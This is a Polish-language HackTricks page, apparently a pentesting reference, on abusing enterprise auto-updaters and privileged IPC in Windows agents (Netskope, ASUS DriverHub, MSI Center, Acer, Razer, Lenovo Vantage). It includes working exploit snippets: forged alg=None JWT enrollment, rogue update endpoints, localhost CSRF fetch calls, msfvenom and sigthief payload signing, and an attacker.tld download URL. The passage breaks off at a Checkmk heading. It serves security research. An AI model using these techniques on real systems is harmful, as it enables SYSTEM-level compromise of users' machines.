# <span class="translation-source-anchor" id="abusing-enterprise-auto-updaters-and-privileged-ipc-eg-netskope-asus--msi"></span>Nadużywanie korporacyjnych automatycznych aktualizatorów i uprzywilejowanego IPC (np. Netskope, ASUS i MSI)

{{#include ../../banners/hacktricks-training.md}}

Ta strona uogólnia klasę lokalnych łańcuchów eskalacji uprawnień w systemie Windows, spotykanych w korporacyjnych agentach i aktualizatorach punktów końcowych, które udostępniają łatwo dostępny interfejs IPC oraz uprzywilejowany mechanizm aktualizacji. Reprezentatywnym przykładem jest Netskope Client dla Windows < R129 (CVE-2025-0309), gdzie użytkownik o niskich uprawnieniach może wymusić rejestrację na serwerze kontrolowanym przez atakującego, a następnie dostarczyć złośliwy plik MSI, który instaluje usługa SYSTEM.<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

Najważniejsze pomysły, które można wykorzystać przeciwko podobnym produktom:
- Nadużyj lokalnego interfejsu IPC uprzywilejowanej usługi, aby wymusić ponowną rejestrację lub rekonfigurację z użyciem serwera atakującego.
- Zaimplementuj punkty końcowe aktualizacji dostawcy, dostarcz nieuczciwy główny certyfikat urzędu certyfikacji (Trusted Root CA) i skieruj aktualizator na złośliwy, „podpisany” pakiet.
- Wykorzystaj słabe kontrole podpisującego (listy dozwolonych CN), opcjonalne flagi skrótu i zbyt liberalne właściwości MSI.
- Jeśli IPC jest „szyfrowane”, wyprowadź klucz/IV z identyfikatorów komputera dostępnych do odczytu dla wszystkich, zapisanych w rejestrze.
- Jeśli usługa ogranicza wywołujących na podstawie ścieżki obrazu/nazwy procesu, wstrzyknij kod do procesu z listy dozwolonych albo uruchom go w stanie wstrzymania i załaduj swoją bibliotekę DLL za pomocą minimalnej poprawki kontekstu wątku.

Niestandardowe lokalne usługi TCP wymagają takiej samej weryfikacji tożsamości i granic danych wejściowych, nawet jeśli wymagają kodu PIN lub innych danych uwierzytelniających aplikacji. Ustal, z jakim procesem i efektywnym kontem usługi powiązany jest nasłuchujący punkt końcowy, a następnie sprawdź dokładną wdrożoną wersję pliku binarnego i to, czy długość pól kontrolowanych przez wywołującego jest sprawdzana przed skopiowaniem ich do buforów o stałym rozmiarze lub użyciem do utworzenia polecenia dla procesu potomnego. [Wskazówki firmy Microsoft dotyczące przepełnień bufora](https://learn.microsoft.com/en-us/windows/win32/secbp/avoiding-buffer-overruns) wyjaśniają, dlaczego niesprawdzone dane wejściowe z zewnątrz są niebezpieczne w uprzywilejowanym kodzie natywnym. Nasłuchujący punkt końcowy na interfejsie loopback, zakodowane na stałe dane uwierzytelniające ani sama nazwa procesu nie dowodzą występowania uszkodzenia pamięci ani wykonania kodu z uprawnieniami SYSTEM; osiągalność, autoryzacja, ścieżka wykonania kodu i mechanizmy ograniczające ryzyko to odrębne warunki. Rutynowe rozpoznanie należy prowadzić pasywnie, zamiast wysyłać do działającej usługi dane wejściowe o długości wywołującej awarię.

---
## <span class="translation-source-anchor" id="1-forcing-enrollment-to-an-attacker-server-via-localhost-ipc"></span>1) Wymuszanie rejestracji na serwerze atakującego za pośrednictwem lokalnego IPC

Wiele agentów jest dostarczanych z procesem interfejsu użytkownika działającym w trybie użytkownika, który komunikuje się z usługą SYSTEM przez lokalny protokół TCP, używając formatu JSON.

Zaobserwowano w Netskope:
- Interfejs użytkownika: stAgentUI (niski poziom integralności) ↔ Usługa: stAgentSvc (SYSTEM)
- Identyfikator polecenia IPC 148: IDP_USER_PROVISIONING_WITH_TOKEN

Przebieg exploita:
1) Utwórz token rejestracyjny JWT, którego deklaracje kontrolują host backendu (np. AddonUrl). Użyj alg=None, aby podpis nie był wymagany.
2) Wyślij komunikat IPC wywołujący polecenie rejestracji, wraz z tokenem JWT i nazwą dzierżawy:

```json
{
  "148": {
    "idpTokenValue": "<JWT with AddonUrl=attacker-host; header alg=None>",
    "tenantName": "TestOrg"
  }
}
```

3) Usługa zacznie wysyłać żądania rejestracji/konfiguracji do twojego nieuczciwego serwera, np.:
- /v1/externalhost?service=enrollment
- /config/user/getbrandingbyemail

Notes:
- Jeśli weryfikacja wywołującego opiera się na ścieżce/nazwie, wyślij żądanie z pliku binarnego dostawcy znajdującego się na liście dozwolonych (zob. §4).<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="network-exposed-management-ipc"></span>Zarządzające IPC dostępne przez sieć

Ta granica zaufania nie zawsze ogranicza się do localhost. W opisanym przypadku MyReport Updater 2.1.1 usługa `LocalSystem` nasłuchiwała na wszystkich interfejsach i akceptowała nieuwierzytelnioną zmianę konfiguracji gRPC dotyczącą hosta referencyjnego, portu i trybu działania. Wariant zdalny wymagał zarówno dostępu sieciowego do nasłuchującej usługi, jak i dostępu wychodzącego z usługi do wybranego hosta referencyjnego. Oceń te kwestie niezależnie od tego, czy późniejszy przepływ pakietu może przekroczyć granicę zapisu plików.<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-hijacking-the-update-channel-to-run-code-as-system"></span>2) Przejęcie kanału aktualizacji w celu uruchomienia kodu jako SYSTEM

Gdy klient połączy się z twoim serwerem, zaimplementuj wymagane punkty końcowe i skieruj go na złośliwy plik MSI. Typowa sekwencja:

1) /v2/config/org/clientconfig → Zwróć konfigurację JSON z bardzo krótkim interwałem aktualizacji, np.:
```json
{
  "clientUpdate": { "updateIntervalInMin": 1 },
  "check_msi_digest": false
}
```
2) /config/ca/cert → Zwróć certyfikat CA w formacie PEM. Usługa zainstaluje go w magazynie zaufanych głównych urzędów certyfikacji komputera lokalnego.
3) /v2/checkupdate → Przekaż metadane wskazujące na złośliwy plik MSI i fałszywą wersję.

Omijanie typowych kontroli spotykanych w praktyce:
- Lista dozwolonych CN wystawcy: usługa może sprawdzać jedynie, czy CN podmiotu ma wartość „netSkope Inc” lub „Netskope, Inc.”. Nieuczciwy urząd CA może wystawić certyfikat końcowy z takim CN i podpisać plik MSI.
- Właściwość CERT_DIGEST: dodaj do pliku MSI nieszkodliwą właściwość o nazwie CERT_DIGEST. Podczas instalacji nie jest ona weryfikowana.
- Opcjonalna weryfikacja skrótu: flaga konfiguracji (np. check_msi_digest=false) wyłącza dodatkową walidację kryptograficzną.

Wynik: usługa SYSTEM instaluje twój plik MSI z
C:\ProgramData\Netskope\stAgent\data\*.msi
uruchamiając dowolny kod jako NT AUTHORITY\SYSTEM.<sup>[[1]](#references)[[2]](#references)</sup>

Wniosek dotyczący omijania poprawek: jeśli dostawca w odpowiedzi umieszcza na liście dozwolonych kilka „zaufanych” domen zamiast kryptograficznie uwierzytelniać źródło aktualizacji, poszukaj należących do dostawcy przekierowań lub odwrotnych serwerów proxy, które nadal pozwalają ci kierować ruchem. W przypadku Netskope późniejsze publiczne badania wykazały, że listę dozwolonych z epoki R129 można było nadal wykorzystać za pośrednictwem `rproxy.goskope.com`, które pośredniczyło w dostępie do treści Azure App Service kontrolowanych przez atakującego. Traktuj listy dozwolonych nazw hostów jako przeszkodę spowalniającą, a nie granicę zaufania.<sup>[[14]](#references)</sup>

Innym trybem awarii są **wewnętrznie spójne, lecz nieuwierzytelnione metadane pakietu**. W przypadku MyReport host referencyjny kontrolowany przez atakującego udostępniał zmodyfikowane archiwum, a pośrednik zmieniał wartości skrótu MD5 i rozmiaru dostawcy, zanim dotarły one do programu aktualizującego. Zgodność tych wartości potwierdzała spójność odpowiedzi, a nie pochodzenie od dostawcy; nie było potrzebne żadne zderzenie MD5. Katalog instalacji wskazany przez wywołującego sprawił następnie, że uprzywilejowane rozpakowywanie stało się granicą zapisu plików. Wynikająca z tego możliwość ładowania bibliotek DLL została omówiona w części [łączenie dowolnego zapisu pliku z przejęciem biblioteki DLL](dll-hijacking/#chaining-an-arbitrary-file-write-into-a-missing-dll-hijack).<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="3-forging-encrypted-ipc-requests-when-present"></span>3) Tworzenie zaszyfrowanych żądań IPC (jeśli występują)

Od wersji R127 Netskope umieszczał JSON IPC w polu encryptData, które wygląda jak Base64. Analiza wsteczna wykazała, że używany jest AES, a klucz i wektor IV są wyprowadzane z wartości rejestru dostępnych do odczytu dla każdego użytkownika:
- Klucz = HKLM\SOFTWARE\NetSkope\Provisioning\nsdeviceidnew
- IV  = HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProductID

Atakujący mogą odtworzyć szyfrowanie i wysyłać prawidłowe, zaszyfrowane polecenia jako zwykły użytkownik.<sup>[[1]](#references)[[2]](#references)</sup> Ogólna wskazówka: jeśli agent nagle zaczyna „szyfrować” swoje IPC, sprawdź, czy jako materiał nie są używane identyfikatory urządzeń, identyfikatory GUID produktów lub identyfikatory instalacji przechowywane w HKLM.

---
## <span class="translation-source-anchor" id="4-bypassing-ipc-caller-allow-lists-pathname-checks"></span>4) Omijanie list dozwolonych nadawców IPC (kontrole ścieżki/nazwy)

Niektóre usługi próbują uwierzytelnić drugą stronę, ustalając PID połączenia TCP i porównując ścieżkę/nazwę obrazu z listą dozwolonych plików binarnych dostawcy, znajdujących się w Program Files (np. stagentui.exe, bwansvc.exe, epdlp.exe).

Dwa praktyczne sposoby obejścia:
- Wstrzyknięcie biblioteki DLL do procesu z listy dozwolonych (np. nsdiag.exe) i przekazywanie żądań IPC z jego wnętrza.
- Uruchomienie pliku binarnego z listy dozwolonych w stanie wstrzymania i załadowanie pomocniczej biblioteki DLL proxy bez użycia CreateRemoteThread (zob. §5), aby spełnić reguły ochrony przed manipulacją wymuszane przez sterownik.<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="5-tamper-protection-friendly-injection-suspended-process--ntcontinue-patch"></span>5) Wstrzykiwanie zgodne z ochroną przed manipulacją: wstrzymany proces + modyfikacja NtContinue

Produkty często zawierają sterownik minifiltra/wywołań zwrotnych OB (np. Stadrv), który odbiera niebezpieczne uprawnienia uchwytom do chronionych procesów:
- Proces: usuwa uprawnienia PROCESS_TERMINATE, PROCESS_CREATE_THREAD, PROCESS_VM_READ, PROCESS_DUP_HANDLE, PROCESS_SUSPEND_RESUME
- Wątek: ogranicza uprawnienia do THREAD_GET_CONTEXT, THREAD_QUERY_LIMITED_INFORMATION, THREAD_RESUME, SYNCHRONIZE

Niezawodny moduł ładujący działający w trybie użytkownika, który respektuje te ograniczenia:
1) Utwórz proces z pliku binarnego dostawcy, używając CREATE_SUSPENDED.
2) Uzyskaj uchwyty, które nadal możesz otrzymać: PROCESS_VM_WRITE | PROCESS_VM_OPERATION dla procesu oraz uchwyt wątku z THREAD_GET_CONTEXT/THREAD_SET_CONTEXT (albo tylko THREAD_RESUME, jeśli modyfikujesz kod pod znanym adresem RIP).
3) Zastąp ntdll!NtContinue (lub inny wczesny, gwarantowanie zmapowany fragment kodu pośredniczącego) krótkim kodem, który wywołuje LoadLibraryW ze ścieżką do Twojej biblioteki DLL, a następnie wraca.
4) Wznów wątek funkcją ResumeThread, aby uruchomić kod w procesie i załadować bibliotekę DLL.

Ponieważ nie użyto uprawnień PROCESS_CREATE_THREAD ani PROCESS_SUSPEND_RESUME w odniesieniu do już chronionego procesu (to Ty go utworzyłeś), zasady sterownika są spełnione.<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="6-practical-tooling"></span>6) Praktyczne narzędzia
- NachoVPN (wtyczka Netskope) automatyzuje tworzenie nieautoryzowanego urzędu certyfikacji, podpisywanie złośliwych instalatorów MSI i udostępnia wymagane punkty końcowe: /v2/config/org/clientconfig, /config/ca/cert, /v2/checkupdate.<sup>[[3]](#references)</sup>
- UpSkope to niestandardowy klient IPC, który tworzy dowolne komunikaty IPC (opcjonalnie szyfrowane AES) i zawiera mechanizm wstrzykiwania do wstrzymanego procesu, aby wysyłać je z pliku binarnego znajdującego się na liście dozwolonych.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="7-fast-triage-workflow-for-unknown-updateripc-surfaces"></span>7) Szybka procedura wstępnej analizy nieznanych interfejsów aktualizatora/IPC

W przypadku nowego agenta punktu końcowego lub pakietu narzędzi „pomocniczych” do płyty głównej zwykle wystarczy szybki przegląd, aby ocenić, czy mamy do czynienia z obiecującym celem do podniesienia uprawnień:<sup>[[6]](#references)</sup>

1) Wykryj nasłuchujące usługi loopback i ustal, które procesy dostawcy je obsługują:

```powershell
Get-NetTCPConnection -State Listen |
  Where-Object {$_.LocalAddress -in @('127.0.0.1', '::1', '0.0.0.0', '::')} |
  Select-Object LocalAddress,LocalPort,OwningProcess,
    @{n='Process';e={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Path}}
```

2) Wyszukaj potencjalne nazwane potoki:

```powershell
[System.IO.Directory]::GetFiles("\\.\pipe\") | Select-String -Pattern 'asus|msi|razer|acer|agent|update'
```

3) Przeanalizuj dane routingu przechowywane w rejestrze i używane przez serwery IPC oparte na wtyczkach:

```powershell
Get-ChildItem 'HKLM:\SOFTWARE\WOW6432Node\MSI\MSI Center\Component' |
  Select-Object PSChildName
```

4) Najpierw wyodrębnij nazwy punktów końcowych, klucze JSON i identyfikatory poleceń z klienta działającego w trybie użytkownika. Spakowane interfejsy Electron/.NET często ujawniają pełny schemat:

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.js','C:\Program Files\Vendor\**\*.dll' `
  -Pattern '127.0.0.1|localhost|UpdateApp|checkupdate|NamedPipe|LaunchProcess|Origin'
```

5) Szukaj właściwego warunku zaufania, a nie tylko ścieżki kodu, która ostatecznie uruchamia proces:

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.exe','C:\Program Files\Vendor\**\*.dll','C:\Program Files\Vendor\**\*.js' `
  -Pattern 'WinVerifyTrust|CryptQueryObject|Origin|Referer|Subject|CN=|ExecuteTask|LaunchProcess|CreateProcessAsUser'
```

Warto priorytetowo potraktować następujące wzorce:
- `CryptQueryObject`/analiza certyfikatu bez `WinVerifyTrust` zwykle oznacza, że założono „certyfikat istnieje” = „certyfikat jest zaufany”, co umożliwia klonowanie certyfikatów lub inne sztuczki z fałszywym podpisującym.
- Sprawdzanie podciągu lub sufiksu w polach `Origin`, `Referer`, adresach URL pobierania, nazwach procesów lub CN-ach podpisujących nie stanowi uwierzytelniania. `contains(".vendor.com")` da się zwykle wykorzystać, stosując kontrolowane przez atakującego podobnie wyglądające domeny.
- Jeśli interfejs graficzny o niskich uprawnieniach sam decyduje, że „plik jest zaufany”, a broker SYSTEM jedynie korzysta z tego wyniku, załatanie lub ponowna implementacja biblioteki DLL/JS po stronie klienta często całkowicie omija tę granicę (podział walidacji w stylu Razera).
- Jeśli broker kopiuje ładunek do `%TEMP%`/`C:\Windows\Temp`, a następnie waliduje go lub planuje jego uruchomienie z tej ścieżki, natychmiast sprawdź możliwość podmiany w oknie TOCTOU oraz obecność sąsiednich modułów wtyczek udostępniających alternatywne opakowania `ExecuteTask()` ze słabszymi kontrolami.<sup>[[6]](#references)</sup>

W przypadku celów intensywnie korzystających z nazwanych potoków PipeViewer pozwala szybko wykryć słabe listy DACL i potoki osiągalne zdalnie, zanim zaczniesz szczegółowo analizować protokół.<sup>[[11]](#references)</sup>

Jeśli cel uwierzytelnia wywołujących wyłącznie na podstawie PID, ścieżki obrazu lub nazwy procesu, potraktuj to jako przeszkodę, a nie granicę zabezpieczeń: często wystarczy wstrzyknięcie kodu do legalnego klienta albo nawiązanie połączenia z procesu znajdującego się na liście dozwolonych, aby spełnić kontrole serwera. W przypadku nazwanych potoków więcej informacji o tej technice zawiera [ta strona o podszywaniu się pod klienta i nadużywaniu potoków](named-pipe-client-impersonation.md).

W przypadku uprzywilejowanego **brokera czyszczenia lub przywracania** sprawdź zarówno granicę zaufania dotyczącą ścieżek, jak i listę ACL potoku. Wywołujący o niższych uprawnieniach może być w stanie wybrać miejsce docelowe przywracania lub zmienić nazwę przygotowanego artefaktu kopii zapasowej w udostępnionym katalogu, nawet jeśli plik wykonywalny usługi i jej katalog instalacyjny są chronione. Osobno potwierdź, że wywołujący może wywołać polecenie przywracania, zmodyfikować dokładny przygotowany plik wejściowy lub jego nazwę, że broker działa z wyższymi uprawnieniami oraz że operacja przywracania rzeczywiście zapisuje dane w wybranej chronionej lokalizacji. Sam katalog przygotowawczy z prawem zapisu lub potok z prawem odczytu nie dowodzi możliwości dowolnego zapisu z podwyższonymi uprawnieniami; mapowanie lokalizacji docelowej i zachowanie usługi wymagają przeglądu kodu lub kontrolowanych testów. Podczas biernego rozpoznania nie uruchamiaj nieznanego polecenia czyszczenia, ponieważ może ono usunąć pliki użytkownika.

---
## <span class="translation-source-anchor" id="8-modular-add-in-brokers-authenticated-only-by-vendor-signatures-lenovo-vantage-pattern"></span>8) Modułowe brokery dodatków uwierzytelniające wyłącznie na podstawie podpisów dostawcy (wzorzec Lenovo Vantage)

Nowszym wariantem wartym zbadania jest **broker RPC z podpisanym klientem**: proces Lenovo o niskich uprawnieniach, podpisany przez Lenovo, komunikuje się z usługą SYSTEM, a usługa przekazuje polecenia JSON do zestawu dodatków opisanych w XML w katalogu `%ProgramData%`. Gdy uda się uzyskać wykonanie kodu **wewnątrz dowolnego zaakceptowanego podpisanego klienta**, każdy kontrakt `runas="system"` staje się częścią powierzchni ataku.<sup>[[15]](#references)</sup>

Wartościowe techniki zaobserwowane w badaniach Lenovo Vantage:
- **Uznawanie wywołującego za zaufanego, ponieważ podpisał go dostawca**: badacze uzyskali uwierzytelniony kontekst, kopiując plik EXE podpisany przez Lenovo do katalogu z prawem zapisu i spełniając warunek bocznego ładowania biblioteki DLL (`profapi.dll`), dzięki czemu dowolny kod uruchamiał się wewnątrz klienta, któremu usługa już ufała.
- **Wykrywanie powierzchni ataku na podstawie manifestów**: dodatki są deklarowane w plikach `C:\ProgramData\Lenovo\Vantage\Addins\*.xml`; kilka kontraktów działa jako `SYSTEM`, dlatego enumeracja tych manifestów często szybciej ujawnia rzeczywiste uprzywilejowane operacje niż inżynieria wsteczna samego brokera.
- **Błędy poszczególnych poleceń ukryte za uwierzytelnionym kanałem**: po wejściu do zaufanego klienta publiczne badania wykazały błędy traversalu ścieżek i wyścigu w poleceniach aktualizacji/instalacji, nadużycia surowego SQL w uprzywilejowanych bazach ustawień oraz kontrole ścieżek rejestru oparte na podciągach, które umożliwiały zapis poza zamierzonym kluczem.

Przydatne rozpoznanie celu:

```powershell
Get-ChildItem "$env:ProgramData\Lenovo\Vantage\Addins" -Filter *.xml |
  Select-String -Pattern 'runas="system"|<name>|<namespace>'
```

```powershell
Select-String -Path 'C:\Program Files\Lenovo\**\*.dll','C:\Program Files\Lenovo\**\*.exe' `
  -Pattern 'contract|command|payload|DeleteTable|DeleteSetting|Set-KeyChildren|DownloadAndInstallAppComponent|InstallOnly'
```

Praktyczny wniosek: gdy pakiet narzędzi udostępnia brokera, który najpierw uwierzytelnia **proces wywołujący** , a dopiero potem przekazuje żądania do dziesiątek poleceń wtyczek/dodatków, nie poprzestawaj na obejściu początkowej kontroli zaufania. Zrzutuj tabelę manifestów/kontraktów i niezależnie testuj fuzzingiem każde polecenie o wysokich uprawnieniach; za uwierzytelnionym kanałem zwykle kryje się kilka błędów drugiego etapu.

---
## <span class="translation-source-anchor" id="1-browser-to-localhost-csrf-against-privileged-http-apis-asus-driverhub"></span>1) CSRF z przeglądarki do localhosta przeciwko uprzywilejowanym interfejsom API HTTP (ASUS DriverHub)

DriverHub udostępnia działającą w trybie użytkownika usługę HTTP (ADU.exe) pod adresem 127.0.0.1:53000, która oczekuje wywołań z przeglądarki pochodzących z https://driverhub.asus.com. Filtr źródła po prostu wykonuje `string_contains(".asus.com")` na nagłówku Origin oraz adresach URL pobierania udostępnianych przez `/asus/v1.0/*`. Każdy host kontrolowany przez atakującego, taki jak `https://driverhub.asus.com.attacker.tld`, przechodzi więc kontrolę i może wysyłać z JavaScriptu żądania zmieniające stan.<sup>[[6]](#references)</sup> Zobacz [Podstawy CSRF](../../pentesting-web/csrf-cross-site-request-forgery.md), aby poznać dodatkowe sposoby obejścia zabezpieczeń.

Praktyczny przebieg:
1) Zarejestruj domenę zawierającą `.asus.com` i umieść na niej złośliwą stronę internetową.
2) Użyj `fetch` lub XHR, aby wywołać uprzywilejowany punkt końcowy (np. `Reboot`, `UpdateApp`) pod adresem `http://127.0.0.1:53000`.
3) Wyślij treść JSON oczekiwaną przez procedurę obsługi — spakowany kod JS interfejsu pokazuje poniższy schemat.

```javascript
fetch("http://127.0.0.1:53000/asus/v1.0/Reboot", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ Event: [{ Cmd: "Reboot" }] })
});
```

Nawet pokazane poniżej polecenie PowerShell działa, gdy nagłówek Origin zostanie sfałszowany na zaufaną wartość:

```powershell
Invoke-WebRequest -Uri "http://127.0.0.1:53000/asus/v1.0/Reboot" -Method Post \
  -Headers @{Origin="https://driverhub.asus.com"; "Content-Type"="application/json"} \
  -Body (@{Event=@(@{Cmd="Reboot"})}|ConvertTo-Json)
```

Każda wizyta w przeglądarce na stronie atakującego staje się więc lokalnym atakiem CSRF wymagającym jednego kliknięcia (lub żadnego, przez `onload`), który uruchamia pomocniczy proces SYSTEM.

---
## <span class="translation-source-anchor" id="2-insecure-code-signing-verification--certificate-cloning-asus-updateapp"></span>2) Niebezpieczna weryfikacja podpisu kodu i klonowanie certyfikatu (ASUS UpdateApp)

`/asus/v1.0/UpdateApp` pobiera dowolne pliki wykonywalne określone w treści JSON i buforuje je w `C:\ProgramData\ASUS\AsusDriverHub\SupportTemp`. Walidacja adresu URL pobierania korzysta z tej samej logiki wyszukiwania podciągu, więc akceptowany jest `http://updates.asus.com.attacker.tld:8000/payload.exe`. Po pobraniu ADU.exe jedynie sprawdza, czy plik PE zawiera podpis i czy ciąg Subject odpowiada ASUS, po czym go uruchamia — bez `WinVerifyTrust` i bez weryfikacji łańcucha certyfikatów.

Aby wykorzystać ten mechanizm:
1) Utwórz payload (np. `msfvenom -p windows/exec CMD=notepad.exe -f exe -o payload.exe`).
2) Sklonuj do niego certyfikat podpisującego ASUS (np. `python sigthief.py -i ASUS-DriverHub-Installer.exe -t payload.exe -o pwn.exe`).
3) Umieść `pwn.exe` w domenie podszywającej się pod `.asus.com` i uruchom UpdateApp za pomocą opisanego wyżej ataku CSRF z przeglądarki.

Ponieważ zarówno filtry Origin, jak i URL działają na podstawie podciągów, a weryfikacja podpisu jedynie porównuje ciągi znaków, DriverHub pobiera i uruchamia plik binarny atakującego z podwyższonymi uprawnieniami.<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk"></span>1) TOCTOU w ścieżkach kopiowania/uruchamiania aktualizatora (MSI Center CMD_AutoUpdateSDK)

Usługa MSI Center działająca jako SYSTEM udostępnia protokół TCP, w którym każda ramka ma format `4-byte ComponentID || 8-byte CommandID || ASCII arguments`. Główny komponent (Component ID `0f 27 00 00`) zawiera `CMD_AutoUpdateSDK = {05 03 01 08 FF FF FF FC}`. Jego procedura obsługi:
1) Kopiuje dostarczony plik wykonywalny do `C:\Windows\Temp\MSI Center SDK.exe`.
2) Weryfikuje podpis za pomocą `CS_CommonAPI.EX_CA::Verify` (podmiot certyfikatu musi być równy „MICRO-STAR INTERNATIONAL CO., LTD.”, a `WinVerifyTrust` musi zakończyć się powodzeniem).
3) Tworzy zaplanowane zadanie uruchamiające plik tymczasowy jako SYSTEM z argumentami kontrolowanymi przez atakującego.

Skopiowany plik nie jest blokowany między weryfikacją a wywołaniem `ExecuteTask()`. Atakujący może:
- Wysłać ramkę A wskazującą prawidłowy plik binarny podpisany przez MSI (co gwarantuje pomyślne przejście weryfikacji podpisu i umieszczenie zadania w kolejce).
- Ścigać się, wysyłając wielokrotnie ramki B wskazujące złośliwy ładunek i nadpisując `MSI Center SDK.exe` zaraz po zakończeniu weryfikacji.

Gdy harmonogram uruchomi zadanie, wykona nadpisany plik jako SYSTEM, mimo że zweryfikowano oryginalny plik. Niezawodne wykorzystanie luki polega na użyciu dwóch gorutyn/wątków, które nieustannie wysyłają CMD_AutoUpdateSDK, aż uda się wykorzystać okno TOCTOU.<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-abusing-custom-system-level-ipc--impersonation-msi-center--acer-control-centre"></span>2) Nadużywanie niestandardowej komunikacji IPC na poziomie SYSTEM i podszywania się (MSI Center + Acer Control Centre)

### <span class="translation-source-anchor" id="msi-center-tcp-command-sets"></span>Zestawy poleceń TCP w MSI Center
- Każda wtyczka/biblioteka DLL załadowana przez `MSI.CentralServer.exe` otrzymuje identyfikator komponentu zapisany w `HKLM\SOFTWARE\MSI\MSI_CentralServer`. Pierwsze 4 bajty ramki wskazują komponent, co pozwala atakującym kierować polecenia do dowolnych modułów.
- Wtyczki mogą definiować własne procedury uruchamiania zadań. `Support\API_Support.dll` udostępnia `CMD_Common_RunAMDVbFlashSetup = {05 03 01 08 01 00 03 03}` i bezpośrednio wywołuje `API_Support.EX_Task::ExecuteTask()` **bez weryfikacji podpisu** – każdy użytkownik lokalny może wskazać `C:\Users\<user>\Desktop\payload.exe` i w przewidywalny sposób uzyskać wykonanie jako SYSTEM.
- Przechwycenie ruchu na interfejsie loopback w Wiresharku lub instrumentacja plików binarnych .NET w dnSpy szybko ujawnia mapowanie komponentów na polecenia; następnie można odtwarzać ramki za pomocą własnych klientów w Go/Pythonie.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="acer-control-centre-named-pipes--impersonation-levels"></span>Potoki nazwane Acer Control Centre i poziomy podszywania się
- `ACCSvc.exe` (SYSTEM) udostępnia `\\.\pipe\treadstone_service_LightMode`, a jego dyskrecjonalna lista kontroli dostępu zezwala na połączenia klientów zdalnych (np. `\\TARGET\pipe\treadstone_service_LightMode`). Wysłanie identyfikatora polecenia `7` wraz ze ścieżką do pliku wywołuje procedurę usługi uruchamiającą proces.
- Biblioteka klienta serializuje bajt znacznika końcowego (113) wraz z argumentami. Instrumentacja dynamiczna za pomocą Fridy/`TsDotNetLib` (wskazówki dotyczące instrumentacji znajdziesz w [Narzędzia do inżynierii wstecznej i podstawowe metody](../../reversing/reversing-tools-basic-methods/README.md)) pokazuje, że natywny moduł obsługi mapuje tę wartość na `SECURITY_IMPERSONATION_LEVEL` i identyfikator SID integralności przed wywołaniem `CreateProcessAsUser`.
- Zamiana 113 (`0x71`) na 114 (`0x72`) kieruje wykonanie do gałęzi ogólnej, która zachowuje pełny token SYSTEM i ustawia identyfikator SID wysokiego poziomu integralności (`S-1-16-12288`). W rezultacie uruchomiony plik binarny działa jako SYSTEM bez ograniczeń, zarówno lokalnie, jak i na innym komputerze.
- Połącz to z udostępnioną flagą instalatora (`Setup.exe -nocheck`), aby uruchomić ACC nawet na maszynach wirtualnych w laboratorium i przetestować potok bez sprzętu producenta.<sup>[[6]](#references)</sup>

Te błędy IPC pokazują, dlaczego usługi nasłuchujące na localhost muszą wymagać wzajemnego uwierzytelniania (identyfikatory SID ALPC, filtry `ImpersonationLevel=Impersonation`, filtrowanie tokenów) oraz dlaczego pomocnicze funkcje „uruchamiania dowolnego pliku binarnego” we wszystkich modułach muszą stosować tę samą weryfikację podpisów.

---
## <span class="translation-source-anchor" id="3-comipc-elevator-helpers-backed-by-weak-user-mode-validation-razer-synapse-4"></span>3) Pomocnicy „elevator” COM/IPC oparte na słabej walidacji w trybie użytkownika (Razer Synapse 4)

Razer Synapse 4 dodał do tej rodziny kolejny przydatny wzorzec: użytkownik o niskich uprawnieniach może poprosić pomocnika COM o uruchomienie procesu za pośrednictwem `RzUtility.Elevator`, podczas gdy decyzja o zaufaniu jest delegowana do biblioteki DLL działającej w trybie użytkownika (`simple_service.dll`), zamiast być solidnie egzekwowana w granicy uprzywilejowanego kontekstu.

Zaobserwowana ścieżka wykorzystania:
- Utwórz instancję obiektu COM `RzUtility.Elevator`.
- Wywołaj `LaunchProcessNoWait(<path>, "", 1)`, aby zażądać uruchomienia z podwyższonymi uprawnieniami.
- W publicznym PoC przed wysłaniem żądania usuwa się kontrolę podpisu PE w `simple_service.dll`, co pozwala uruchomić dowolny plik wykonywalny wybrany przez atakującego.<sup>[[6]](#references)[[10]](#references)</sup>

Minimalne wywołanie w PowerShellu:

```powershell
$com = New-Object -ComObject 'RzUtility.Elevator'
$com.LaunchProcessNoWait("C:\Users\Public\payload.exe", "", 1)
```

Ogólny wniosek: podczas analizowania wstecznego zestawów „pomocników” nie poprzestawaj na lokalnym TCP ani nazwanych potokach. Sprawdź, czy istnieją klasy COM o nazwach takich jak `Elevator`, `Launcher`, `Updater` lub `Utility`, a następnie zweryfikuj, czy usługa uprzywilejowana sama sprawdza docelowy plik binarny, czy jedynie ufa wynikowi obliczonemu przez podatną na modyfikacje bibliotekę DLL klienta działającą w trybie użytkownika. Ten wzorzec występuje nie tylko w produktach Razera: każdy podzielony projekt, w którym broker o wysokich uprawnieniach korzysta z decyzji „zezwól/odmów” pochodzącej z części o niskich uprawnieniach, może stanowić powierzchnię eskalacji uprawnień.


---
## <span class="translation-source-anchor" id="predictable-temp-script-execution-during-msi-repair-checkmk-agent--cve-2024-0670"></span>Przewidywalne uruchamianie skryptu tymczasowego podczas naprawy MSI (Checkmk Agent / CVE-2024-0670)

Niektóre agenty systemu Windows nadal wykonują uprzywilejowane działania, zapisując tymczasowy plik `.cmd` w lokalizacji `C:\Windows\Temp` i uruchamiając go jako `SYSTEM`. Jeśli nazwa pliku jest przewidywalna, a usługa nie odtwarza bezpiecznie już istniejących plików, użytkownik o niskich uprawnieniach może wcześniej utworzyć przyszły plik tymczasowy jako **tylko do odczytu** i sprawić, że uprzywilejowany proces uruchomi kontrolowaną przez atakującego zawartość zamiast własnego skryptu.

Zaobserwowano w podatnych kompilacjach Checkmk Agent:
